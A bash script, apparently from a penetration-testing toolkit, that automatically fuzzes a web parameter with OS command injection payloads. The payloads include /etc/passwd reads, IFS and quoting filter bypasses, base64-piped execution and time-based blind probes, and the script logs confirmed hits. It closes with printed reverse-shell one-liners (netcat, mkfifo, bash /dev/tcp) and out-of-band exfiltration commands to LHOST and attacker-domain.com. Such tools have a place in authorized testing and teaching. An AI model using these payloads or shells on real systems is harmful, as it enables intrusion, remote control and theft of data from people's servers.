#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - OS Command Injection Tester
#
# Usage:
#   ./cmdi_tester.sh <URL_WITH_FUZZ> [METHOD] [OUTPUT_DIR]
#
# Examples:
#   ./cmdi_tester.sh "http://10.10.10.10/ping.php?ip=FUZZ"
#   ./cmdi_tester.sh "http://10.10.10.10/api/tools" POST
#
# FUZZ placeholder is replaced with command injection payloads.
# Authorized lab/assessment environments only.
# ============================================================

set -u

URL_TEMPLATE="${1:-}"
METHOD="${2:-GET}"
OUT="${3:-/tmp/cmdi_$(date +%s)}"

if [[ -z "$URL_TEMPLATE" ]]; then
    echo "Usage: $0 <URL_WITH_FUZZ> [GET|POST] [OUTPUT_DIR]"
    echo "  Example: $0 'http://10.10.10.10/ping.php?ip=FUZZ'"
    echo "  Example: $0 'http://10.10.10.10/status?host=FUZZ' GET ./cmdi_out"
    exit 1
fi

mkdir -p "$OUT"

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
RED='\033[0;31m'; BLUE='\033[0;34m'; NC='\033[0m'

ok()   { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
info() { echo -e "${BLUE}[*]${NC} $1"; }
hit()  { echo -e "${RED}[!!!]${NC} $1"; }
label(){ echo -e "\n${CYAN}━━━ $1 ━━━${NC}"; }

echo -e "${CYAN}"
echo "╔══════════════════════════════════════════════════════════╗"
echo "║           OS COMMAND INJECTION TESTER                   ║"
echo "║    Direct Execution | Blind Time-Based | Filter Bypass  ║"
echo "╚══════════════════════════════════════════════════════════╝"
echo -e "${NC}"
echo "Target  : $URL_TEMPLATE"
echo "Method  : $METHOD"
echo "Output  : $OUT"
echo

# ─────────────────────────────────────────────
# Command Injection Payloads
# ─────────────────────────────────────────────

# Direct Output Payloads
declare -a DIRECT_PAYLOADS=(
    ";id"
    "|id"
    "||id"
    "&id"
    "&&id"
    ";whoami"
    "|whoami"
    "&whoami"
    "\`id\`"
    "\$(id)"
    "\nwhoami\n"
    "%0aid%0a"
    "%0awhoami%0a"
    "|cat /etc/passwd"
    ";cat /etc/passwd"
    "&type C:\\Windows\\win.ini"
    ";type C:\\Windows\\win.ini"
    # Space bypasses
    ";cat\${IFS}/etc/passwd"
    "|cat\$IFS\$9/etc/passwd"
    ";{cat,/etc/passwd}"
    "|cat</etc/passwd"
    # Quoting bypasses
    ";w'h'o'a'm'i"
    ";w\"h\"o\"a\"m\"i"
    # Base64 decoded execution (Linux)
    ";echo\${IFS}aWQ=|base64\${IFS}-d|sh"
)

# Time-Based Blind Payloads (5-second sleep)
declare -a TIME_PAYLOADS=(
    ";sleep 5"
    "|sleep 5"
    "&sleep 5"
    "&&sleep 5"
    "||sleep 5"
    "\`sleep 5\`"
    "\$(sleep 5)"
    "%0asleep 5%0a"
    # Windows timeout / ping delay
    "&ping -n 6 127.0.0.1"
    "|ping -n 6 127.0.0.1"
    "&timeout /t 5"
)

# ─────────────────────────────────────────────
# Execution Engine
# ─────────────────────────────────────────────
HITS_FILE="$OUT/cmdi_hits.txt"
> "$HITS_FILE"
HIT_COUNT=0
TESTED=0

# Phase 1: Direct Output Injection Test
label "PHASE 1: DIRECT OUTPUT REFLECTION TEST"
info "Testing $((${#DIRECT_PAYLOADS[@]})) direct command injection payloads..."

for payload in "${DIRECT_PAYLOADS[@]}"; do
    TESTED=$((TESTED + 1))
    ENCODED_PAYLOAD=$(python3 -c "import urllib.parse, sys; print(urllib.parse.quote(sys.argv[1]))" "$payload" 2>/dev/null || echo "$payload")

    if [[ "$URL_TEMPLATE" == *"FUZZ"* ]]; then
        TEST_URL="${URL_TEMPLATE//FUZZ/$ENCODED_PAYLOAD}"
    else
        TEST_URL="${URL_TEMPLATE}${ENCODED_PAYLOAD}"
    fi

    if [[ "$METHOD" == "POST" ]]; then
        BODY=$(curl -sk --max-time 8 -X POST -d "$payload" "$URL_TEMPLATE" 2>/dev/null)
    else
        BODY=$(curl -sk --max-time 8 "$TEST_URL" 2>/dev/null)
    fi

    # Check for signature indicators
    if echo "$BODY" | grep -qiE 'uid=[0-9]+\(.*gid=[0-9]+\(|root:x:0:0:|\[boot loader\]|for 16-bit app support|nt authority\\system'; then
        hit "COMMAND INJECTION CONFIRMED: $payload"
        HIT_COUNT=$((HIT_COUNT + 1))
        {
            echo "========================================"
            echo "VULNERABLE PAYLOAD : $payload"
            echo "URL / TARGET       : $TEST_URL"
            echo "RESPONSE SNIPPET   :"
            echo "$BODY" | grep -iE 'uid=|root:|boot loader|nt authority' | head -n 5
            echo "========================================"
            echo
        } >> "$HITS_FILE"
        echo "$BODY" | grep -iE 'uid=|root:|boot loader|nt authority' | head -n 3
    fi

    printf "\r[*] Probed %d payloads | Confirmed Hits: %d" "$TESTED" "$HIT_COUNT"
done
echo

# Phase 2: Time-Based Blind Injection Test
label "PHASE 2: TIME-BASED BLIND INJECTION TEST"
info "Testing $((${#TIME_PAYLOADS[@]})) blind delay payloads (target >= 5 seconds)..."

for payload in "${TIME_PAYLOADS[@]}"; do
    TESTED=$((TESTED + 1))
    ENCODED_PAYLOAD=$(python3 -c "import urllib.parse, sys; print(urllib.parse.quote(sys.argv[1]))" "$payload" 2>/dev/null || echo "$payload")

    if [[ "$URL_TEMPLATE" == *"FUZZ"* ]]; then
        TEST_URL="${URL_TEMPLATE//FUZZ/$ENCODED_PAYLOAD}"
    else
        TEST_URL="${URL_TEMPLATE}${ENCODED_PAYLOAD}"
    fi

    START_SEC=$(date +%s)
    if [[ "$METHOD" == "POST" ]]; then
        curl -sk --max-time 15 -X POST -d "$payload" "$URL_TEMPLATE" >/dev/null 2>&1
    else
        curl -sk --max-time 15 "$TEST_URL" >/dev/null 2>&1
    fi
    END_SEC=$(date +%s)
    DURATION=$((END_SEC - START_SEC))

    if [[ $DURATION -ge 5 ]]; then
        hit "TIME-BASED BLIND CMDI CONFIRMED ($DURATION sec delay): $payload"
        HIT_COUNT=$((HIT_COUNT + 1))
        {
            echo "========================================"
            echo "BLIND TIME-BASED CMDI : $payload"
            echo "ELAPSED DURATION      : ${DURATION}s"
            echo "TARGET URL            : $TEST_URL"
            echo "========================================"
            echo
        } >> "$HITS_FILE"
    fi

    printf "\r[*] Probed %d payloads | Confirmed Hits: %d" "$TESTED" "$HIT_COUNT"
done
echo
echo

# ─────────────────────────────────────────────
# Manual Exploitation Reference
# ─────────────────────────────────────────────
label "REVERSE SHELL & EXPLOITATION ONE-LINERS"
echo -e "${GREEN}[1] Netcat Reverse Shell:${NC}"
echo "  ;nc -e /bin/bash LHOST LPORT"
echo "  ;rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc LHOST LPORT >/tmp/f"
echo
echo -e "${GREEN}[2] Pure Bash Reverse Shell:${NC}"
echo "  ;bash -c 'bash -i >& /dev/tcp/LHOST/LPORT 0>&1'"
echo
echo -e "${GREEN}[3] Out-Of-Band Data Exfiltration (DNS / HTTP):${NC}"
echo "  ;curl http://LHOST:8080/\$(whoami)"
echo "  ;nslookup \$(whoami).attacker-domain.com"
echo
echo -e "${GREEN}[4] Base64 Encoded Bypass:${NC}"
echo "  # echo 'bash -i >& /dev/tcp/LHOST/LPORT 0>&1' | base64"
echo "  ;echo <B64_STRING>|base64 -d|bash"
echo

echo "============================================================"
echo "CMDI TESTER SUMMARY"
echo "============================================================"
echo "Total Payloads Tested : $TESTED"
echo "Confirmed Hits        : $HIT_COUNT"
echo "Output Directory      : $OUT"
[[ -s "$HITS_FILE" ]] && echo "Hits Saved To         : $HITS_FILE"
echo "============================================================"

ok "Command injection assessment complete."
